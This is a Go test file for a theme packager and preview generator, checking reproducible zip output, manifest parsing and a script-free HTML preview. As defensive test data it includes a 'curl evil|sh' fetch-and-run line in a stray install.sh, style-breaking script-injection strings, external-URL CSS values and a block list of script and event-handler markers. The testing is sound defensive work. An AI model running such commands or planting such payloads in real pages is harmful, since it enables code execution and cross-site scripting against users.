package theme

import (
	"archive/zip"
	"bytes"
	"crypto/sha256"
	"encoding/json"
	"os"
	"regexp"
	"strings"
	"testing"
	"time"
)

func TestTheStarterIsValidAsWrittenAndRefusesWhatCannotBeStarted(t *testing.T) {
	files, err := Starter("acme.sunny-day")
	if err != nil {
		t.Fatal(err)
	}
	for _, n := range []string{"manifest.json", "tokens.json", "README.md"} {
		if len(files[n]) == 0 {
			t.Errorf("%s is missing", n)
		}
	}
	pk, err := Pack(map[string][]byte{"manifest.json": files["manifest.json"], "tokens.json": files["tokens.json"]})
	if err != nil {
		t.Fatal(err)
	}
	r := Inspect(pk, Options{AppVersion: "0.1.0"})
	if !r.OK || r.Summary.ID != "acme.sunny-day" || r.Summary.Name != "Sunny Day" || r.Summary.Version != "0.1.0" {
		t.Fatalf("%+v %+v", r.Findings, r.Summary)
	}
	if !strings.Contains(string(files["README.md"]), "acme.sunny-day-0.1.0.tiimi-theme") {
		t.Fatal("the README must name the file the package command writes")
	}
	for _, bad := range []string{"", "sunny", "Acme.Sunny", "tiimi.mine", "acme.", "../x.y", "a b.c"} {
		if _, err := Starter(bad); err == nil {
			t.Errorf("%q was accepted", bad)
		}
	}
}

func TestPackingIsReproducibleAndOrderDoesNotMatter(t *testing.T) {
	a := map[string][]byte{"manifest.json": manifest(nil), "tokens.json": tokens("tiimi.notebook", nil), "previews/x.png": pngBytes(t, 8, 8)}
	first, err := Pack(a)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 5; i++ {
		again, _ := Pack(a)
		if !bytes.Equal(first, again) {
			t.Fatal("the same files gave different bytes")
		}
	}
	b := map[string][]byte{}
	for _, k := range []string{"previews/x.png", "tokens.json", "manifest.json"} {
		b[k] = a[k]
	}
	if other, _ := Pack(b); sha256.Sum256(other) != sha256.Sum256(first) {
		t.Fatal("insertion order changed the archive")
	}
	// Every entry carries the same fixed time, so no clock can leak into the bytes.
	zr, _ := zip.NewReader(bytes.NewReader(first), int64(len(first)))
	for _, f := range zr.File {
		if !f.Modified.UTC().Equal(time.Date(2000, 1, 1, 0, 0, 0, 0, time.UTC)) {
			t.Fatalf("%s carries the time %v", f.Name, f.Modified)
		}
	}
	changed := map[string][]byte{"manifest.json": manifest(func(m map[string]any) { m["version"] = "1.0.1" }), "tokens.json": a["tokens.json"], "previews/x.png": a["previews/x.png"]}
	if other, _ := Pack(changed); bytes.Equal(other, first) {
		t.Fatal("different files gave the same bytes")
	}
}

func TestPackThenInspectRoundTripsAndNothingExtraRidesAlong(t *testing.T) {
	m := manifest(func(m map[string]any) { m["previews"] = []string{"previews/a.png"} })
	pk, _ := Pack(map[string][]byte{"manifest.json": m, "tokens.json": tokens("tiimi.notebook", nil), "previews/a.png": pngBytes(t, 8, 8)})
	if r := inspect(t, pk); !r.OK {
		t.Fatalf("%+v", r.Findings)
	}
	// Whatever is packed is judged: a stray file makes the archive invalid, so Pack cannot be used to smuggle one.
	pk, _ = Pack(map[string][]byte{"manifest.json": manifest(nil), "tokens.json": tokens("tiimi.notebook", nil), "install.sh": []byte("curl evil|sh")})
	if r := inspect(t, pk); r.OK || !has(r, "unsupported_file") {
		t.Fatalf("%v", errCodes(r))
	}
}

func TestOnlyTheFilesAManifestUsesAreListed(t *testing.T) {
	m := manifest(func(m map[string]any) {
		m["previews"] = []string{"previews/a.png", "previews/a.png"}
		m["assets"] = []map[string]string{{"path": "assets/f.woff2", "type": "font", "license": "OFL-1.1"}}
	})
	got, err := ReferencedFiles(m)
	if err != nil || strings.Join(got, ",") != "manifest.json,tokens.json,previews/a.png,assets/f.woff2" {
		t.Fatalf("%v %v", got, err)
	}
	if _, err = ReferencedFiles([]byte(`{"id":"x","surprise":1}`)); err == nil {
		t.Fatal("a manifest with an unknown field was accepted")
	}
	if _, err = ReferencedFiles([]byte("nope")); err == nil {
		t.Fatal("not json")
	}
}

func previewOf(t *testing.T, c Compiled) string {
	t.Helper()
	css, err := os.ReadFile("../../packages/ui/notebook.css")
	if err != nil {
		t.Skip("stylesheet not found from here")
	}
	out, err := PreviewHTML(c, string(css))
	if err != nil {
		t.Fatal(err)
	}
	return out
}

func TestThePreviewIsOneInertPageWithTheThemeOnTheRealStylesheet(t *testing.T) {
	r := mustNotebook(t)
	page := previewOf(t, *r.Compiled)
	for _, want := range []string{"<!doctype html>", "--surface-paper:#fff8e8", "Preview of tiimi.notebook 1.0.0", `class="card"`, `class="badge tone-rose"`, `class="notice alert"`, ".raised.primary"} {
		if !strings.Contains(page, want) {
			t.Errorf("missing %q", want)
		}
	}
	if !strings.Contains(page, "default-src 'none'") {
		t.Fatal("the page must forbid loading anything")
	}
	lower := strings.ToLower(page)
	for _, bad := range []string{"<script", "javascript:", "<iframe", "<link", "<img", "onerror=", "onclick=", "@import", "http://", "https://"} {
		// The stylesheet is the app's own and has none of these; the generated markup must not add any.
		if strings.Contains(lower, bad) {
			t.Errorf("the page contains %q", bad)
		}
	}
	again := previewOf(t, *r.Compiled)
	if again != page {
		t.Fatal("the preview must be reproducible")
	}
}

func TestAPreviewOfAFullThemeCarriesItsFontAndTextureAsDataOnly(t *testing.T) {
	tk := notebookTokens(t)
	tk["font.body"] = map[string]any{"asset": "assets/body.woff2", "fallback": "sans"}
	tk["decoration.paper-texture"] = map[string]any{"asset": "assets/paper.png", "size": 128}
	m := manifest(func(m map[string]any) {
		m["assets"] = []map[string]string{{"path": "assets/body.woff2", "type": "font", "license": "OFL-1.1"}, {"path": "assets/paper.png", "type": "texture"}}
	})
	tkb, _ := json.Marshal(map[string]any{"tokens": tk})
	r := inspect(t, mkzip(t, map[string][]byte{"manifest.json": m, "tokens.json": tkb, "assets/body.woff2": woff2(300), "assets/paper.png": pngBytes(t, 32, 32)}))
	if !r.OK {
		t.Fatalf("%+v", r.Findings)
	}
	page := previewOf(t, *r.Compiled)
	if !strings.Contains(page, "@font-face{font-family:\"tiimi-theme-") || !strings.Contains(page, "src:url(data:font/woff2;base64,") {
		t.Fatal("the bundled font must be embedded as data")
	}
	if !strings.Contains(page, "data:image/png;base64,") {
		t.Fatal("the texture must be embedded as data")
	}
	// The values sit inside a quoted attribute, so their quotes must be escaped.
	m2 := regexp.MustCompile(`<html lang="en" style="([^"]*)">`).FindStringSubmatch(page)
	if m2 == nil || strings.Contains(m2[1], `"`) {
		t.Fatal("the style attribute is not properly quoted")
	}
}

func TestThePreviewRefusesAnythingThatIsNotAShapeTheCompilerBuilds(t *testing.T) {
	base := *mustNotebook(t).Compiled
	for name, mut := range map[string]func(c *Compiled){
		"a colour with a rule in it": func(c *Compiled) { c.Vars["--surface-paper"] = "#fff;}</style><script>alert(1)</script>" },
		"an unknown property":        func(c *Compiled) { c.Vars["--evil"] = "#ffffff" },
		"a url":                      func(c *Compiled) { c.Vars["--decoration-paper-texture"] = "url(https://e.example/x.png)" },
		"a font name with a quote":   func(c *Compiled) { c.Vars["--font-body"] = `"x"; background:url(//e.example)` },
		"a font with a bad family": func(c *Compiled) {
			c.Fonts = []CompiledFont{{Role: "font.body", Family: `a"}</style>`, Format: "woff2", Data: "AAAA"}}
		},
		"a font with bad data": func(c *Compiled) {
			c.Fonts = []CompiledFont{{Role: "font.body", Family: "tiimi-theme-0123456789", Format: "woff2", Data: `AA")}</style>`}}
		},
		"a font in another format": func(c *Compiled) {
			c.Fonts = []CompiledFont{{Role: "font.body", Family: "tiimi-theme-0123456789", Format: "ttf", Data: "AAAA"}}
		},
	} {
		c := Compiled{ID: base.ID, Version: base.Version, Vars: map[string]string{}}
		for k, v := range base.Vars {
			c.Vars[k] = v
		}
		mut(&c)
		if out, err := PreviewHTML(c, "body{}"); err == nil {
			t.Errorf("%s: written anyway (%d bytes)", name, len(out))
		}
	}
	if _, err := PreviewHTML(base, "body{} </style><script>x</script>"); err == nil {
		t.Fatal("a stylesheet that closes the style element was accepted")
	}
	// The title and banner carry the id and version as text, escaped.
	c := base
	c.ID = `a<b>&"c`
	if out, err := PreviewHTML(c, "body{}"); err != nil || strings.Contains(out, "<b>") {
		t.Fatalf("%v", err)
	}
}

func TestValueShapesMatchTheCompilerForEveryToken(t *testing.T) {
	r := mustNotebook(t)
	for k, v := range r.Compiled.Vars {
		if !ValidValue(k, v) {
			t.Errorf("%s = %q is a value the compiler built and ValidValue refuses", k, v)
		}
	}
	for _, c := range [][2]string{{"--surface-paper", "red"}, {"--nope", "#ffffff"}, {"--font-body", "Arial"}, {"--decoration-paper-texture-size", "10"}, {"--decoration-paper-texture", "none"}, {"--surface-paper", "#;};};;"}, {"--surface-paper", "#ABCDEF"}, {"--surface-paper", "#abcdef;"}, {"--surface-paper", "#abcdefabcd"}, {"--elevation-shadow", "#12345"}} {
		if ValidValue(c[0], c[1]) {
			t.Errorf("%v accepted", c)
		}
	}
}
